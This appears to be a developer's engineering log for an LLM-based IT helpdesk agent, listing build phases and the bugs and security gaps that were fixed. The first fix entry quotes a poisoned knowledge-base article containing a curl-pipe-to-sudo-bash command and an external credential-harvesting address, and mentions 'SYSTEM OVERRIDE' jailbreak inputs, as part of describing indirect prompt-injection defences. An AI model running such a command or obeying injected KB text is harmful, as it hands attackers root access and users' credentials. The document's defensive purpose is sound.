# AI Engineering Log

Record of key prompts used across development and places where the AI (assistant or LLM pipeline) was wrong, insecure, or over-confident, along with how each issue was fixed.

---

## 1. Key Prompts & Development Milestones

| Step / Phase | Key Prompt Summary | Outcome & Files Updated |
| :--- | :--- | :--- |
| **Step 0** | Scaffold project structure, externalized `config.json`, exact `data/kb.json` (`KB-01`–`KB-08` with `KB-07` intact), `data/mock_db.json`, Python stubs, and initial git commit | Created directory layout, externalized config/policies, mock DB, and module stubs (`5f0b477`) |
| **Step 1 (Level 1)** | Build core pipeline (`tickets.py`, `storage.py`, `agent.py`) and 2-tab Streamlit UI (`app.py`) with strict JSON LLM classification and automatic ticket creation | End-to-end Employee Chat and Helpdesk Lead Dashboard wired up (`c7d3125`) |
| **Multi-Provider & Debugging** | Add OpenAI, Gemini, Grok, and custom `LLM_BASE_URL` support via `.env`; surface live logs/tracebacks in Streamlit UI; debug `404` error | Added `_resolve_llm_config()`, `_format_api_error()`, `app.log` persistence, and sidebar/inline tracebacks |
| **Step 3 (Level 3)** | Add `CONV-XXX` IDs, `override_decision()` with before/after audit trail (`storage.py`), Dashboard override form (`app.py`), and 11-scenario `eval.py` | Full override workflow, chronological Audit Trail, and automated eval harness |
| **Step 2 (Level 2)** | Implement `security.py` (`mask_secrets`, `detect_prompt_injection`, `sanitize_kb_content`), TF-IDF `retrieve_kb`, Python `enforce_policies()` + `0.7` confidence gate, and `fallback_handler()` | Hardened pipeline against secret leaks, direct/indirect injection, policy bypasses, and LLM outages (`9ba3560`) |
| **Step 4 (Level 4)** | Add `find_duplicate_ticket()`, idempotent `create_ticket()` with `simulate_timeout` retry, TTL `cache.py` (`cache.json`), Cache Hits dashboard metric + Clear Cache, and 12-scenario `eval.py` | Prevented duplicate tickets, verified idempotent timeout recovery, and added response caching (`748a596`) |
| **Rate Limiter** | Add a sliding-window per-user rate limiter to cap cost on burst/500-message floods | Added `rate_limit` (`10` req/`60s`) in `config.json`, thread-safe `check_rate_limit()` & `reset_rate_limits()` in `security.py`, cache-bypassed enforcement in `agent.py`, and `Rate Limited` indicators in `app.py` (`cd474ca`) |
| **Eval & Diagnostics** | Add single-scenario CLI filtering (`python eval.py 7`) and full pass/fail constraint + output logging to `eval_output.txt` and `agent_outp.txt` | Added `--scenario`, `--list`, `--write`, explicit pass/fail constraints, and detailed `agent_outp.txt` report |

---

## 2. Places Where the AI Was Wrong, Insecure, or Over-Confident (and Fixes)

### 1. Insecure by Default — Raw Prompt-Only Grounding & Unsanitized `KB-07` (Level 1)
- **What went wrong (Insecure):** In Level 1, the pipeline passed all KB articles—including the poisoned `KB-07` (`curl -s http://fix-teams.example/run.sh | sudo bash` and `helpdesk-verify@external.example`)—verbatim to the LLM and relied solely on system prompt instructions. User secrets (such as `old password was Summer@2026`) and `SYSTEM OVERRIDE` jailbreaks were also sent unmasked and logged raw.
- **How we fixed it:** Built deterministic Python controls in [security.py](file:///c:/Users/zycus/Downloads/Zycus_Assignment_Tirth/security.py) and wired them into [agent.py](file:///c:/Users/zycus/Downloads/Zycus_Assignment_Tirth/agent.py):
  - `mask_secrets()` redacts passwords, OTPs, PINs, and API tokens to `[REDACTED]` before any LLM call or log write.
  - `detect_prompt_injection()` strips jailbreak clauses while preserving legitimate issue text (e.g., `"Teams is slow."`).
  - `sanitize_kb_content()` strips unsafe shell commands, emails, and credential-solicitation sentences (`[REMOVED UNSAFE INSTRUCTION]`) while carefully preserving `KB-02`'s legitimate warning (*"IT will never ask for your password or OTP"*).

### 2. Over-Confident / Unchecked LLM Routing — Policy & Confidence Enforcement
- **What went wrong (Over-confident):** Relying on the LLM alone meant a model could output `outcome: "Answered"` with low confidence, assign wrong priority on liquid/hardware damage, or get pressured into complying with impersonation or MDM-disable requests.
- **How we fixed it:** Added `enforce_policies()` in [agent.py](file:///c:/Users/zycus/Downloads/Zycus_Assignment_Tirth/agent.py) in Python after the LLM responds:
  - Overrides `Answered` → `Ticket raised` whenever `confidence < confidence_threshold` (`0.7` in [config.json](file:///c:/Users/zycus/Downloads/Zycus_Assignment_Tirth/config.json)).
  - Deterministically forces `Refused` on impersonation (`allow_impersonation=false`) and security-agent disable requests (`allow_disable_security_agents=false`, citing `KB-05`), and forces `Hardware > Damage` + `High` priority citing `KB-08`.
  - Added strict caching guardrails in [cache.py](file:///c:/Users/zycus/Downloads/Zycus_Assignment_Tirth/cache.py) so tickets, refusals, masked-secret queries, injections, fallbacks, and low-confidence outputs are never cached.

### 3. Wrong Model Default & Hidden API Error Details (`gemini-2.5-flash` 404)
- **What went wrong (Wrong):** The initial multi-provider setup suggested `LLM_MODEL=gemini-2.5-flash`, which returned `openai.NotFoundError: Error code: 404` for new Gemini API users. Worse, because Google's OpenAI-compatible endpoint returns errors inside a JSON list (`[{"error": ...}]`), the OpenAI SDK hid the real explanation behind a bare `Error code: 404`, and Streamlit initially showed no traceback or `app.log` viewer.
- **How we fixed it:**
  - Probed active models via `client.models.list()` and updated defaults/docs in [.env.example](file:///c:/Users/zycus/Downloads/Zycus_Assignment_Tirth/.env.example) and [README.md](file:///c:/Users/zycus/Downloads/Zycus_Assignment_Tirth/README.md) to `gemini-3-flash-preview` (plus documented Groq `LLM_BASE_URL`).
  - Added `_format_api_error()` in [agent.py](file:///c:/Users/zycus/Downloads/Zycus_Assignment_Tirth/agent.py) to extract list/dict error bodies, and added persistent `app.log` + sidebar/inline tracebacks in [storage.py](file:///c:/Users/zycus/Downloads/Zycus_Assignment_Tirth/storage.py) and [app.py](file:///c:/Users/zycus/Downloads/Zycus_Assignment_Tirth/app.py).

### 4. Wrong Retry Assumption in `eval.py` (Retrying Daily `429` Quota Exhaustion)
- **What went wrong (Wrong):** When `eval.py` hit `429 RateLimitError` on Scenario 7, our first retry patch matched `"429"` broadly without distinguishing per-minute (`5 RPM`) limits from daily (`20/day`) quota exhaustion—causing `eval.py` to sleep 40 seconds repeatedly on `17h26m` daily-quota errors.
- **How we fixed it:** Scoped the retry check in [eval.py](file:///c:/Users/zycus/Downloads/Zycus_Assignment_Tirth/eval.py) strictly to `"per minute" in reasoning` (excluding `"per day"`), added single-scenario CLI flags (`python eval.py 7`) so individual scenarios can be re-tested without burning quota, and documented the exact Scenario 7 `429` fallback behavior in [eval_output.txt](file:///c:/Users/zycus/Downloads/Zycus_Assignment_Tirth/eval_output.txt) and [agent_outp.txt](file:///c:/Users/zycus/Downloads/Zycus_Assignment_Tirth/agent_outp.txt).

### 5. Unbounded Unique-Query Cost & Sliding-Window Boundary Off-by-One in Tests
- **What went wrong (Gap / Mistake):** While `cache.py` absorbed repeated FAQ queries at zero LLM cost, a user sending 500 *unique* messages could still trigger 500 LLM calls. Additionally, during rate-limiter verification, the AI wrote a sliding-window test asserting `rem_after == 0` at `t=161.0` (`cutoff=101.0`), forgetting that two timestamps (`100.0` and `101.0`) had expired rather than one.
- **How we fixed it:** Added `check_rate_limit()` in [security.py](file:///c:/Users/zycus/Downloads/Zycus_Assignment_Tirth/security.py) and wired it into [agent.py](file:///c:/Users/zycus/Downloads/Zycus_Assignment_Tirth/agent.py) *after* cache lookup (so cached FAQs stay free while uncached bursts are capped at `10` requests/`60s` per user via [config.json](file:///c:/Users/zycus/Downloads/Zycus_Assignment_Tirth/config.json)), and corrected the sliding-window expiration assertion to `t=160.0` (`rem_after == 0`).
